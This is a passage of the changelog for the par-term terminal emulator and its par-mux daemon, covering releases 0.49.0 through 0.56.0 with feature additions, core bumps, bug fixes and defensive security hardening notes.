- **Sub-crate versions for this release**: `par-term-tmux` 0.3.3 (adapts to the core 0.89 `TmuxNotification::Output` generation field), `par-term-mux` 0.7.2 (in-process test-daemon shutdown signal at teardown).

## [0.56.0] - 2026-11-22

### Changed
- **`use_mux_by_default` now defaults to off.** New tabs in an unattached window are plain local shells, and par-mux is used only on explicit attach — turning the daemon-window flow into an opt-in. Opt back in with `use_mux_by_default: true` in `config.yaml` or **Settings › Sessions › par-mux › New tabs default to par-mux**; existing configs that set the key explicitly are unaffected, restored windows keep their recorded sessions, and the profile editor's **Use Mux By Default** chooser now displays the real global default in its Inherit row. See [MIGRATION.md](docs/guides/MIGRATION.md) and [TABS.md](docs/features/TABS.md).
- **Core bumped to `par-term-emu-core-rust` 0.87.0**, which also rebuilds the bundled par-mux daemon: the attach settings dialog's integrations tab scrolls and selects (all 16 rows reachable for the first time), each integration row distinguishes a detected agent binary from an installed hook with an `i` bulk-install for detected-but-unhooked agents, and `par-mux --cmd doctor` reports the daemon's macOS responsible-process attribution (`healthy`/`tainted` verdicts naming the bare-fork shapes that silently lose LAN egress and TCC consent). Restage the daemon with `scripts/build-par-mux.sh`. The streaming-CSP breaking change in 0.87.0 (removed `allow_blob_connect_src`) does not touch par-term.
- **Sub-crate versions for this release**: `par-term-config` 0.20.0 (the default flip), `par-term-settings-ui` 0.24.1 (settings layout fixes below).

### Fixed
- **The standalone settings window no longer clips its content at the right edge.** The reported Retina overflow was not a pixels bug: egui's `horizontal_wrapped` can never wrap between nested `ui.horizontal` scopes, so the General tab's Common rows laid out at their full natural width (~843pt in a 770pt window) and never reflowed on resize. The rows now wrap between controls, with a layout-extent test pinning every tab at the window's default size plus a reflow case. See [SETTINGS.md](docs/features/SETTINGS.md).
- **Every settings tab fits the window at its 550pt minimum width.** The shared footer row wrapped (it alone fixed ten tabs), the Keys grid collapses to name-over-controls pairs below the threshold, the Effects curl-command rows wrap with their command box shrinking, and the Profiles drawer row wraps — zero controls hidden and no config-write behavior changed. A per-tab 550pt test pins it.
- **Security dependency bump: `url` 2.5.9** for [RUSTSEC-2026-0592](https://rustsec.org/advisories/RUSTSEC-2026-0592) (stack overflow in `Url::origin()` on nested `blob:` URLs). Lockfile-only.

## [0.55.0] - 2026-11-21

### Added
- **`make install` Developer-ID-signs everything it lays down.** A new `scripts/sign-installed-artifact.sh` signs the `~/.cargo/bin` binaries, the staged par-mux daemon, and the macOS `.app` under stable code-signing identifiers, so reinstalling no longer mints a fresh unsigned identity that macOS privacy treats as unknown — the failure mode that silently dropped the par-mux daemon's Local Network access on every reinstall. Without a Developer ID identity in the keychain the install still succeeds with a loud warning; a codesign failure fails the install; non-macOS is a no-op. See [ENTERPRISE_DEPLOYMENT.md](docs/ENTERPRISE_DEPLOYMENT.md).

### Changed
- **Core bumped to `par-term-emu-core-rust` 0.86.0** (from 0.84.1, via 0.85.0), which also rebuilds the bundled par-mux daemon: 0.85.0 externalizes pane grids and pane/session env out of the state file (format v4 — pane snapshots become content-addressed `<stem>.panes/` files and env moves to a `0600` sidecar store, so neither grid mass nor secrets ride the state JSON any more; v4 reads v3 in place and an upgrade keeps the tree), replays every pane of a window on an attach switch-back (a pane that reflowed while its window went unwatched no longer comes back wedged), resumes agents in their own working directory (`agent_cwd` — a claude session that moved itself into a worktree resumes there instead of the main checkout), prints a did-you-mean verb hint when a NAME-form start fails, and Developer-ID-signs its installed artifacts; 0.86.0 routes a launchd-managed default-instance daemon's `par-mux --restart` through its launchd job so the fresh daemon stays launchd-managed and keeps its TCC and Local Network grants, and fixes the install.sh exclusivity check's unbound-variable crash.
- **Sub-crate versions for this release**: `par-term-mux` 0.7.1 (dependency metadata — unused `par-term-config` dep dropped, remaining deps gated under the crate's `mux` feature).

### Fixed
- **CI seed-test gating and toolchain pins.** The backlog-overflow seed test is gated unix-only (it exercises Unix-only daemon behavior) and every workflow's toolchain pin is aligned to 1.100.0, so Windows CI no longer fails on it.

## [0.54.0] - 2026-11-20

### Added
- **Mirror reflow follows the daemon's advertisement (ENH-045).** When the par-mux daemon advertises reflow support for mirrored panes, the client now follows it — a resize that reflows the daemon pane reflows the mirror's view too, instead of leaving the mirror on stale line wrapping. See [MUX.md](docs/features/MUX.md).
- **Core opt-in resize, scrollback, and width settings.** New settings expose the core library's opt-in terminal knobs: reflow-on-resize behavior, scrollback sizing, and grid width can now be set from the config and the Settings UI. See [CONFIG_REFERENCE.md](docs/CONFIG_REFERENCE.md).
- **OutputBudgetExceeded notifications.** When the core's untrusted-output budget refuses a payload (the DoS guard introduced in core 0.81), the refusal surfaces as a rate-limited notification instead of passing silently. See [NOTIFICATIONS.md](docs/features/NOTIFICATIONS.md).

### Changed
- **Core bumped to `par-term-emu-core-rust` 0.84.1** (from 0.80.0, via 0.81.0, 0.82.0, 0.83.0, and 0.84.0), which also rebuilds the bundled par-mux daemon: 0.81.0 added the kitty RGBA pixel cap and the untrusted-output budget plus roster release-notice fixes, and 0.84.1 fixed the attach socket resolution so `par-mux attach` reaches daemons by explicit path and pane-env socket (the core half of this release's `PAR_MUX_SOCKET` fix) and split the attach renderer's frame model and input routing into their own modules.
- **`make install` now installs the macOS app bundle.** On macOS it builds the signed `.app`, installs it to `/Applications`, and runs the ACP bridge install alongside the `~/.cargo/bin` binaries; Linux and Windows keep the binaries-only behavior. `make bundle-install` remains as a backwards-compatible alias.
- **Rust 1.100.0 toolchain.** The workspace builds on 1.100.0 with the lockfile refreshed and clippy fixes applied; `cargo-deny` advisories stay green.
- Dependency sweep: unused dependencies dropped and redundant `homepage` fields removed across the workspace.
- **Sub-crate versions for this release**: `par-term-config` 0.19.0 (the new resize/scrollback/width settings), `par-term-terminal` 0.9.0 (ENH-045 mirror reflow), `par-term-mux` 0.7.0 (ENH-045), `par-term-settings-ui` 0.24.0 (controls for the new settings), `par-term-render` 0.13.1, `par-term-tmux` 0.3.2, `par-term-update` 0.6.1, `par-term-acp` 0.7.1, `par-term-ssh` 0.2.4, `par-term-mcp` 0.3.1, `par-term-fonts` 0.3.3, `par-term-input` 0.2.1, `par-term-keybindings` 0.2.2, `par-term-scripting` 0.3.1.

### Fixed
- **`PAR_MUX_SOCKET` is honored for `--attach`.** `par-term --attach` now attaches to the daemon the variable names instead of resolving by name and spawning a named daemon when it is missing — the escape hatch for reaching a daemon on a non-default socket works as documented. See [MUX.md](docs/features/MUX.md).
- **Session logging streams to disk as events arrive.** Asciicast v2 events are written incrementally instead of buffered for the whole session, so a crash mid-session keeps the recording up to the last event.
- **Auto-logging arms on promoted tabs.** A tab promoted to mux-recording eligibility (for example when it becomes the active mux tab) now arms its auto-logger instead of waiting for the next tab switch.
- **Resize events reach active loggers.** Pane resizes are recorded onto every active session logger's cast, so replays show the geometry changes the session actually had.
- **Cast filenames can no longer collide in the same second.** Same-second loggers get unique cast filenames instead of overwriting each other. See [SESSION_LOGGING.md](docs/features/SESSION_LOGGING.md).
- **PTY resize failures are logged, not swallowed.** A failed PTY resize now logs with the error instead of returning silently — the missing signal when a grid/pane size disagreement appeared.
- **A capture-pane seed arms when the output backlog overflows its cap.** An overflowing pane backlog now triggers a capture-pane seed so the mirror view heals instead of staying stale past the dropped bytes.

### Security
- **chrono replaced with jiff across the workspace (RUSTSEC-2026-0543).** The unmaintained `chrono` dependency is gone from every crate; the advisory's `cargo-deny` entry is ignored with a dated reason pending upstream, and the migration is internal (no public API changes).

## [0.53.0] - 2026-11-08

### Added
- **Drag-and-drop status-bar widget reordering.** The Settings → Status Bar → Widgets section's three columns (Left / Center / Right) are now side-by-side, and widgets rearrange by dragging: drop above or below any row in any column, or on a column's empty area to append, with an insertion line previewing the landing spot. A click without a drag still toggles the widget, and the right-click menu (Move Up / Move Down / Move to <section> / Delete) stays as a fallback. `order` values renumber densely per section on every move, so they stay tidy. See [STATUS_BAR.md](docs/features/STATUS_BAR.md).
- **Mouse-press bypass toast.** When a pane's app consumes a left press (mouse tracking or alt-screen), no local selection starts — the terminal convention is that Shift bypasses tracking, and the first consumed press per pane now posts an info toast naming that bypass instead of leaving it undiscovered. Once per pane. See [MOUSE_FEATURES.md](docs/features/MOUSE_FEATURES.md).

### Changed
- **Core bumped to `par-term-emu-core-rust` 0.80.0** (from 0.77.0, via 0.78.1 and 0.79.0), which also rebuilds the bundled par-mux daemon: the daemon→client relay's three silent drop sites are closed — a stalled client's bounded queue no longer evicts whole chunks (backpressure propagates to the daemon socket instead), the Buffering→Live attach flush retries when the live queue is full, and a lagged websocket subscriber recovers via an in-band damage-less screen resync instead of leaving a hole (0.78.1; the fix behind the stale-pixel card's interleaved-garble class). Control-command rejections log peer credentials (pid/image path or uid) for attribution, a fresh default-instance daemon start hands off to the `com.paulrobello.par-mux` launchd job when loaded (`PAR_MUX_NO_LAUNCHD=1` opts out), and the attach TUI's window picker lists windows only (0.79.0). The attach TUI gains layout selection — `select-layout` with prefix chords M-1..M-5, rebindable as `layout-*` client keys — its tab strip keeps configured width bounds, orphaned iTerm2 multipart transfers are bounded (fail-oldest cap 8, SEC-001), and the mux config split into a config/ directory with public paths unchanged (0.80.0).
- **Deeper stale-pixel diagnostics.** The frame-history ring widens to 256 frames and dumps at the post-resize present and the attach seed-land boundary, so a corruption era's frame timeline lands in the debug log at the heal; an env-gated asciicast replay harness feeds recorded pane bytes through a fresh grid as the emitter-vs-parser bisect oracle (card 01a198054b5d).
- Dependency sweep: 21 crates refreshed in-range at the lock level (no manifest changes).
- **Sub-crate versions for this release**: `par-term-settings-ui` 0.23.0 (drag-and-drop widget reordering), `par-term-config` 0.18.1 (config-watcher test-support tweak), `par-term-terminal` 0.8.1 (asciicast replay harness dev-dependency).

### Fixed
- **Narrow windows no longer smash status-bar segments together.** The bar measures every segment each frame and hides the ones nearest its center first, working outward until the remainder fits — edge segments survive longest, and when nothing fits, nothing is drawn. Hidden widgets are neither drawn nor clickable, and the underlying egui mixed-layout overlap (which could smear sections into each other even when the total width fit) is gone. See [STATUS_BAR.md](docs/features/STATUS_BAR.md).
- **A liveness recovery no longer clears the stale-daemon chip.** The version-mismatch "daemon older than this client" verdict now survives a "responding again" event — previously the first healthy tick flipped the stale chip back to Connected moments after the warning, erasing the persistent signal while the tab still mirrored the wrong daemon. Both session teardowns reset the verdict.

## [0.52.0] - 2026-11-03

### Added
- **Load Average status-bar widget.** A `load_average` widget (off by default, Right section) renders the classic 1/5/15-minute load-average triple from the existing system-monitor poller, right-aligned fixed-width to 999.99 so the columns never jump. Custom status-bar widgets gain the `\(system.load)` format variable. See [STATUS_BAR.md](docs/features/STATUS_BAR.md).
- **New Local Tab action.** A tab context-menu item and bindable action that spawns a local shell tab even while attached to par-mux — the escape hatch for restarting a wedged daemon from inside an attached window. See [TABS.md](docs/features/TABS.md).
- **A local tab after detaching the last tab.** `mux_detach_opens_local_tab` (Settings → Sessions → par-mux, default off): when the explicit Detach action leaves the window with no tabs (every tab was a daemon window), par-term opens a fresh local shell tab instead of leaving an empty window. A daemon death keeps the current behavior. See [MUX.md](docs/features/MUX.md).
- **Attach recovery sweep for lost windows.** Once per attach, when the fresh-attach pump window expires, one drain adopts every live daemon window the client has no tab for — the capability-gated `window-add-replay` verb re-sends the session's windows as pushes on current daemons (core 0.77+), with a `list-windows` reconstruction as the older-daemon fallback. A late push and the sweep dedupe against each other, so neither double-creates a tab. See [MUX.md](docs/features/MUX.md).
- **`PAR_TERM_MAX_DRAWABLES` diagnostic knob.** Caps the macOS CAMetalLayer drawable pool to 2–8 (re-applied after every surface configure); unset leaves wgpu's choice untouched. See [ENVIRONMENT_VARIABLES.md](docs/guides/ENVIRONMENT_VARIABLES.md).

### Changed
- **Core bumped to `par-term-emu-core-rust` 0.77.0** (from 0.75.0, via 0.76), which also rebuilds the bundled par-mux daemon: the daemon now enqueues the refresh-client seed reply after every `%output` it subsumes (one FIFO per client connection), making the seed reply the exact drop boundary for pre-seed output, and adds the `window-add-replay` verb the attach recovery path adopts. The client adopts both, degrading on older daemons.
- **`make install` no longer downgrades a newer daemon.** The bundled par-mux is installed through a guard that compares candidate and installed `--version` stamps semver-wise and replaces the installed binary only when the candidate is strictly newer; a missing install installs fresh, and an unparseable or silent probe never clobbers. The copy stages to a sibling temp file and `mv -f`s, so a running daemon is not killed by an in-place write.
- Stale-pixel diagnostics: the LOST-INVALIDATION canary and the frame-gate, gather, seed, and pump trace lines log at warn level so they fire in normal runs (`log_level: warn`), and a debug-only gather lock-miss / lost-invalidation watcher plus an attach-torture test harness back the investigation (card 01a198054b5d).
- **Sub-crate versions for this release**: `par-term-config` 0.18.0 (`load_average` widget, `mux_detach_opens_local_tab`, the New Local Tab default keybind, the home-config migration guard), `par-term-render` 0.13.0 (`PAR_TERM_MAX_DRAWABLES`), `par-term-settings-ui` 0.22.0 (the detach checkbox and the emoji-icon fix), `par-term-mux` 0.6.0 (seed-ordering adoption and `window-add-replay`).

### Fixed
- **Pane output is no longer dropped when a lock is missed.** All five `%output` routing paths silently dropped a chunk when the terminal lock was busy — a dropped chunk mid cursor-addressed repaint leaves ghost fragments, and it can truncate an OSC 52 so a clipboard write silently never happens. par-mux now buffers missed chunks per pane (1 MiB cap, oldest evicted) and replays them on the pane's next output before the live chunk; plain tmux keeps its previous drop discipline.
- **A fresh attach no longer scrambles pane buffers with pre-seed output.** Bytes that streamed before the attach pump were replayed after the seed's clear+screen, re-applying stale cursor-addressed diffs over the fresh frame — substituted glyphs, dashed box-drawing, missing letters. Seed queueing now drops the pre-seed backlog (the pump forces a full redraw, so the seed screen already contains its effect), the core's seed-reply ordering contract makes the reply the exact drop boundary, and a fresh attach arms a 15-second second-seed pump whose clear+screen lands after any straggling bytes have drained.
- **Lost `%window-add` broadcasts no longer strand tabs.** A `%window-add` push lost during the fresh-attach window (an intermittently missing tab after a fresh attach) is recovered by the once-per-attach sweep above instead of waiting for the next manual detach/reattach cycle.
- **A single par-mux tab can no longer clip the + button.** The session chip rendered left of the tabs at its natural width but was never subtracted from the tabs-area budget; with stretch-to-fill and one tab, the row overflowed and the new-tab button clipped off the bar. Any left-of-tabs widget is now budgeted by construction, and the chip label ellipsizes past 35% of the bar width (80px floor).
- **The real home config is protected from the migration sweep.** Three incidents shared one signature: a launch with `XDG_CONFIG_HOME` overridden but no `PAR_TERM_NO_MIGRATE` treated the real `~/.config/par-term` as a legacy source, renamed its entries into the scratch dir, and removed the real directory — deleting the live config mid-session. The home config is now an opt-in migration source (`PAR_TERM_MIGRATE_HOME_CONFIG`), swept only when explicitly requested with a loud warning, while unambiguous legacy locations (macOS Application Support) migrate as before; the sweep backs the target up before touching it. See [ENVIRONMENT_VARIABLES.md](docs/guides/ENVIRONMENT_VARIABLES.md).
- **Emoji icons restored in the settings sidebar.** egui's `monochrome_emoji_fonts` is kept enabled so 📁-style icons render again instead of tofu.

## [0.51.0] - 2026-10-31

### Added
- **New tabs default to par-mux.** A new tab in an unattached window opens as a local shell while par-term starts (or joins) the default par-mux session; once attached, further new tabs are daemon windows, and restored windows follow the same default. `use_mux_by_default` (global, default on) with a per-profile override keeps opt-out profiles on local shells, and if the daemon cannot start or the create fails the window stays unattached with the tab as a local shell. When the attach lands, the session's first daemon window replaces the first tab if it is still an untouched local shell, instead of leaving a stray empty tab. See [MUX.md](docs/features/MUX.md) and [TABS.md](docs/features/TABS.md).
- **Roster coverage for local panes.** Panes outside the daemon — before attaching, or on an opt-out profile — are scanned by a throttled process detector (at most every 3s) and classified into the agent roster under a synthetic pane-id namespace unreachable by daemon `%N` ids, so local `claude`/`pi`/`omp` sessions appear in the roster, status bar, and next-attention cycle alongside daemon agents. Local rows survive detach and daemon-scoped roster resets.
- **Richer roster presence.** Roster rows carry input presence (`last_input_at`) and a daemon-derived stalled state (a working agent with five quiet minutes), rendered in the roster widget's summary group and hover; the pane context menu shows the `viewer_count`/`cpu_ms` presence tokens. Both are capability-gated for pre-0.72 daemons.
- **Event replay on reconnect.** When a tab reattaches or reconnects after a daemon restart, the client replays the daemon's event ring via `events --since`, so notifications and state changes that fired while detached are adopted instead of lost. An older daemon without the ring skips replay.
- **par-mux named layouts and workspace exit actions in the session picker.** A per-daemon **Layouts** subsection saves the daemon's live pane tree under a name (`save-layout`), and each saved layout row offers **Load** (asks **Confirm Replace**, then sends `load-layout -f`, because loading kills live panes the layout does not cover) and **Delete** (`kill-layout`). Each workspace row gains an **exit** chooser (`remove` / `hold` / `shell`, via `set-exit-action`) showing the effective value. Both are capability-gated, so an older daemon shows neither. The new `manage_mux_layouts` action (menu item and command-palette row) opens the picker. See [MUX.md](docs/features/MUX.md#setup).
- **par-mux graphics replay on attach.** Inline images a program placed in a pane before you attached are drawn again: pane seeds request `refresh-client -G`, and the placements are re-encoded as OSC 1337 images and fed through the pane's own emulator after its screen seed. An older daemon falls back to a plain seed. See [MUX.md](docs/features/MUX.md#inline-graphics-and-file-drops).
- **Dropping a file on a par-mux pane uploads it to the daemon.** The background worker drives the daemon's `upload-begin` / `upload-chunk` / `upload-commit` verbs, the daemon pastes the materialized path into the pane, and a toast reports the result. The daemon's limits (64 KiB chunks, 100 MiB per file, 200-byte names) are checked before any wire traffic. Gateway and local tabs keep pasting the path.

### Changed
- **Core bumped to `par-term-emu-core-rust` 0.75.0** (from 0.66.1, via 0.68–0.74), which also rebuilds the bundled par-mux daemon: the chunked upload verbs (0.68), graphics replay for `refresh-client -G` (0.69), named layouts and workspace exit actions (0.69/0.70), per-pane activity and presence stats in `pane-info` and the roster, `report-state`, the `events` replay ring, and a per-workspace restore policy (0.72), a daemon restart that resumes Claude Code (`claude --resume`) with a continuation prompt so it starts working without a keystroke (0.73, `[daemon] agent-resume-prompt`, on by default; an empty value disables it) and restores each agent's exec-time environment so resumes survive launchd's minimal PATH (0.75), `resize-pane` flags that follow tmux's border semantics — every direction grows the pane, with the attach drag grammar re-aimed to match (0.75; par-term's resize paths are absolute-only and unaffected), bracketed paste (DECSET 2004) in the attach TUI so multi-line pastes arrive framed (0.74), `new-workspace` auto-disambiguating its first session name with `--session-name` to decouple it (0.74), and an env-gated `otel` feature adding opt-in OTLP metrics to feature-built daemons (0.75; default builds compile none). Also: kitty graphics from a previous view are cleared on a re-land, and a nested `claude -p` no longer takes over and then releases its parent pane's roster entry. `TerminalEvent::GraphicsAdded` became a struct variant; the scripting observer is adapted.
- Release and gate hygiene: `make ci` fails while any released tag is newer than the installer pin, and `make bump-installer-ref REF=vX.Y.Z` owns moving it ([RELEASING.md](docs/guides/RELEASING.md) step 4); `make check-window-state-budget` freezes the `WindowState` hub size (audit ARC-001); a nightly workflow runs the full test suite on a schedule.
- Dependency sweep: egui / egui-wgpu / egui-winit 0.37 (the bundled `default_fonts` stack is enabled explicitly, since it left egui's default features), sysinfo 0.40 (its now-fallible constructors are handled: the status-bar monitors and the terminal environment probe report no data instead of failing), jsonc-parser 0.34, lru 0.19, parking_lot 0.13 (forced by core 0.71's lock types), and muda 0.21 for the Linux override, plus in-range lockfile refreshes (zip 9.2.0, log 0.4.35, webbrowser 1.2.6; dtolnay rust-toolchain action pin advanced to current master).

### Fixed
- A pane whose child process dies silently (no exit event reaching the client) redraws once through the shared refresh loop instead of showing a stale screen.
- Dropping a file on a par-mux pane falls back to pasting the path on daemons older than 0.68 instead of failing.
- macOS: `make bundle` signs `par-mux`, `par-term`, and the `.app` with the first Developer ID Application identity in the keychain (hardened runtime, timestamp), and leaves the bundle ad-hoc signed when none exists. `Info.plist` now declares `NSLocalNetworkUsageDescription` for connections to par-mux daemons and devices on the local network.

### Security
- **Agent tool auto-approval is allowlisted by exact name** (audit SEC-001). The `par-term-config` MCP namespace is no longer auto-approved wholesale; each tool name (`config_update`, `shader_diagnostics`, `command_create`, `command_list`, `command_delete`) is listed, and an unknown par-term MCP tool now prompts instead of running. `terminal_screenshot` deliberately still prompts.
- **Agent-set shader paths are restricted to the shaders directory** (audit SEC-003). A `custom_shader`/`cursor_shader` value sent by an ACP/MCP agent must name an existing file inside the canonicalized shaders directory (symlink-safe); the config directory is no longer an auto-approved agent write root (only `.config-update.json` in it is), so a hot-reloaded `config.yaml` write can no longer bypass the check. Re-sending the current value and `null` stay allowed, so user-set paths are preserved, and a changed value no longer applies directly: it parks behind a first-use confirmation dialog (**Activate** / **Ignore**, with the file framed and a queue count) instead of activating from the agent's write path (audit SEC-003 residual).
- **`send_keys_literal` rejects line-breaking text** (audit SEC-002). Text is quoted daemon-safely and `\n`/`\r`/NUL now return `InvalidInput` pointing at `send_keys_hex` — the line-framed wire could previously parse a stray newline as a second daemon command. Library-facing change for a published crate.
- **Plugin git updates are pinned to the reviewed commit** (audit SEC-005). See [PLUGINS.md](docs/features/PLUGINS.md). Library-facing: `update_apply` refuses without a reviewed fetch.
- **Installer URLs are pinned to the release tag** (audit SEC-004): `gh-pages/install-shell-integration.sh` downloads from the pinned release tag instead of `main`; the pin moves to the new tag each release via `make bump-installer-ref` ([RELEASING.md](docs/guides/RELEASING.md) step 4).
- **Self-update download errors redact the URL** (audit ARC-004 consolidation side-effect): validation failures no longer echo the query string or userinfo, which on GitHub's final download hop can carry credentials.

### Changed (library)
- **`par-term-mcp` returns typed `IpcError`s** (audit QA-002) instead of `Result<_, String>`; tool handlers map them to MCP error text. **`par-term-terminal` returns typed `TerminalError`s** instead of `anyhow` and no longer depends on it. Both are breaking API changes for library consumers of the published crates.
- **`par-term-config`: removed zero-caller profile matcher methods** (audit QA-003) — `find_by_tag`, `filter_by_tags`, `get_valid_parents` and their private helper; the shader-path validation helpers are now `#[doc(hidden)]` pending removal. **`par-term-update` grew the shared validated-HTTP surface** (`HostPolicy`, `*_for` functions, `redact_url`) and the root `http::agent()` free function was removed; **`Config::has_shader_files`** is public on `par-term-config`.
- **Sub-crate versions for this release**: `par-term-acp` 0.7.0 (SEC-001 auto-approval inversion), `par-term-ssh` 0.2.3, `par-term-config` 0.17.0 (new `use_mux_by_default` fields), `par-term-mcp` 0.3.0 (typed `IpcError`), `par-term-terminal` 0.8.0 (typed `TerminalError`), `par-term-update` 0.6.0 (validated-HTTP surface), `par-term-keybindings` 0.2.1, `par-term-scripting` 0.3.0 (`update_apply` requires a reviewed fetch, SEC-005), `par-term-render` 0.12.2, `par-term-settings-ui` 0.21.0 (the new par-mux default controls), `par-term-mux` 0.5.0 (`send_keys_literal` wire quoting, events replay, presence stats).

---

## [0.50.0] - 2026-10-24

### Added
- **Move Tab Left / Right / Beginning / End in the tab context menu.** Right-clicking a tab now offers the four move-within-window items alongside the drag and keyboard reorders — the same `Reorder` action a drag emits, so a par-mux tab's move is forwarded to the daemon (`move-window`) and survives reattach. Items are edge-disabled (no wrap), computed from the tab's index recorded at the right-click, and hidden when the menu was opened without one. Pinned by `the_menu_moves_a_tab_left_right_and_to_the_edges`.
- **par-mux workspace git badges.** The session picker's per-daemon Workspaces rows show a branch badge — ` main`, ` feature ↑2 ↓3` — fed by the daemon's client-snapshot git rows (core 0.64+, capability-gated, so an older daemon is never sent the command). Workspaces with a repo checkout, or a shell reporting a live cwd, badge; non-repo and detached workspaces draw nothing, and zero ahead/behind renders as silence. See [MUX.md](docs/features/MUX.md).
- **Question agent state in the roster.** Core 0.64's question state (permission prompts, approval panels) renders with its own glyph and color, distinct from blocked; it ranks above blocked in the next-attention cycle and the palette picker, and a live question overrides a stale local done-unseen mark. `agent-prompt` against a questioning agent stays refused by the daemon.
- **Reactive agent roster refresh.** The daemon's identity-only `%agent-telemetry-changed` push (core 0.64) triggers an immediate `list-agents` re-fetch, so host-attributed project changes land without waiting for the next poll.
- **Adopt hand-launched agent panes.** Core 0.66's `adopt-pane` is wired in: the pane context menu's **Adopt as Agent...** (and **Session › Adopt as Agent...**) opens a kind picker listing every agent kind the daemon's scrape set knows, sends `adopt-pane -t %N <kind>`, and the pane joins the roster immediately with its classification; a kind without scrape patterns surfaces the daemon's refusal. The picker's kind list is drift-tested against the pinned core's bundled scrape engine. See [MUX.md](docs/features/MUX.md).
- **The daemon's derived done agent state.** Core 0.62/0.63 derive done server-side for an idle report on an unviewed pane and demote it when the pane is viewed; the roster renders the daemon's done word directly and maps it to the done-unseen badge.
- **par-mux shell completions.** `make completions-install` installs the bash/zsh/fish completions the bundled par-mux CLI generates.

### Changed
- **Core bumped to `par-term-emu-core-rust` 0.66.1** (via 0.62/0.63): kitty functional keys emit real sequences under disambiguate mode (Delete etc. no longer arrive as PUA CSI-u codes real apps ignore), `PointerShapeChanged` kind-filtered subscriptions match, send-keys quoting is normalized daemon-side, client-snapshot v1 grows git/worktree/agent rows, `%agent-telemetry-changed` pushes arrive, and `adopt-pane` exists. The wire delta is additive; the client-snapshot contract stays v1. The 0.66.1 hotfix closes a dropped-client daemon socket leak and relabels scrape-tier panes at restore.
- **Sub-crate versions**: `par-term-mux` 0.4.0 (adopt-pane client, git-row parsing, telemetry refresh), `par-term-tmux` 0.3.1, `par-term-render` 0.12.1, `par-term-update` 0.5.3.
- Dependency sweep: toolchain 1.99.1, muda 0.21, rodio 0.23 (cpal 0.18), minisign-verify 0.3 — boundary bumps, no source changes.
- Surface-configure diagnostics (surface configure, CAMetalLayer after configure, display-change heal, ...) log at warn level so the brightness-strobe playbook's evidence survives a `log_level: warn` config.

### Fixed
- rename-window names travel as raw trailing text (spaces intact), and reconnect restore no longer shell-quotes them.
- Ad-hoc daemon notifications are delivered to attached clients.
- Blocked reasons carried by agent state pushes are adopted into the roster instead of dropped.
- The bulk agent-hook installer lists all supported agent targets, and the status verb parses as the second token rather than the whole remainder.

### Security
- Transitive `webpki-root-certs` 1.0.10 (RUSTSEC-2026-0383) and `ctutils` 0.4.5 (RUSTSEC-2026-0385) via the core bumps and lock refresh.

---

## [0.49.0] - 2026-10-17

### Added
- **OSC 22 pointer shape.** A program can set the pane's mouse pointer with OSC 22 (CSS cursor names such as `crosshair` or `text`, plus the X11 synonyms TUIs emit, like `sb_h_double_arrow`); par-term applies the shape while it is set and returns to the text cursor when the program clears it. URL hover still wins when a shape is not set. Enabled by core 0.61's `Terminal::pointer_shape()`. See [Mouse Features](docs/features/MOUSE_FEATURES.md).
- **par-mux auto-reconnect** (opt-in). The new `mux_auto_reconnect` setting (Settings › Sessions › par-mux, default off) relaunches the daemon when its connection is lost, re-creates the attached session, and restores the window set — the same tabs with their titles, holding fresh shells (pane content dies with the daemon). A crash-looping daemon is capped at 3 reconnects per 60 s, after which the session chip reports the give-up. See [MUX.md](docs/features/MUX.md).

### Changed
- The par-mux agent-state integrations are now owned and installed by the par-mux binary, like the agent skill before them: `src/mux_hook_installer/` collapses to a thin delegator (Settings status rows parse `par-mux --agent-hooks-status`; startup heal runs `--heal-agent-hooks`; the CLI verbs stream `--(un)install-agent-hooks` / `--(un)install-agent-extensions`), `mux_extension_installer.rs`, the claude/codex/grok installer arms, the `mux_hooks/` scripts, and the `mux_extensions/` TypeScript assets are removed, and the bun-driven extension e2e moves with them (port tracked on the core repo board). Hook assets install under par-mux config directory now; entries par-term installed under its own hooks directory keep working (the scripts are self-guarding) — run `par-term uninstall-mux-hooks` with a pre-migration binary first if you want the old entries cleaned, or reinstall with the new one. Requires the bundled par-mux to be a build with the integration flags (this release bundles one).
- The par-mux agent skill is now owned and installed by the par-mux binary itself: the integrations dialog checkbox runs `par-mux --install-skill` (resolving the binary beside par-term, then on `PATH`) instead of writing a copy embedded in par-term, and `skills/par-mux/SKILL.md` is removed from this repository. The installed skill can no longer drift from the shipped par-mux CLI — it documents the binary you actually have. Requires the bundled par-mux to be a build with the flag (this release bundles one).
- **Core bumped to `par-term-emu-core-rust` 0.61** (via 0.60): OSC 22 pointer-shape parsing; a daemon size report that does not move the window no longer broadcasts `%layout-change` to other clients; `AgentStateChanged` gained a workspace field. Rust toolchain/MSRV is 1.99.0.
- **Local CI-parity gate.** `make checkall-ci` now runs `make ci` plus `cargo deny check`, matching the push-CI workflow; `checkall` stays the fast gate.
- **Sub-crate versions**: `par-term-config` 0.16.0 (new `mux_auto_reconnect` field), `par-term-terminal` 0.7.0 (`pointer_shape()`), `par-term-settings-ui` 0.20.0.
- Docs across `docs/` synced to the current implementation.

### Fixed
- Claude Code's busy title frames (U+25D0/U+25D1, idle U+2733) render as carried glyphs instead of a tofu box — the tab-title sanitizer's fast path now maps BMP symbols, not only SMP emoji.
- Toast kind icons and dismiss buttons, and the tab-title substitutions, use nerd PUA glyphs the embedded symbols fallback always carries (U+F00C/U+F00D family) instead of codepoints no font in the egui stack has.
- Divider-drag resize in an attached tab scales its request to the daemon's session grid (the smallest attached client), so a drag no longer collapses a pane to one column.
- macOS: the staged `par-mux` daemon is re-signed adhoc after being copied next to par-term, so its first launch is not killed by taskgated (SIGKILL, exit 137, CODESIGNING namespace).
- A daemon size report that does not move the window no longer bounces layouts between two attached clients.

### Security
- **`zip` 8.6.0 → 9.0.4** (RUSTSEC-2026-0367, -0368, -0369: SUID/SGID bits preserved during extraction, symlink targets escaping the destination, permissions applied through symlinks). par-term extracts archives entry-by-entry with its own path validation rather than `ZipArchive::extract()`, but the self-updater and shader installer unpack downloaded archives, so the dependency moves to the patched line. The stale quick-xml advisory ignores were retired (the lockfile already sits at 0.41.0), and CI's cargo-deny pin moves to 0.20.2, which flags ignore entries that match no crate.

---

## [0.48.0] - 2026-10-10

### Added

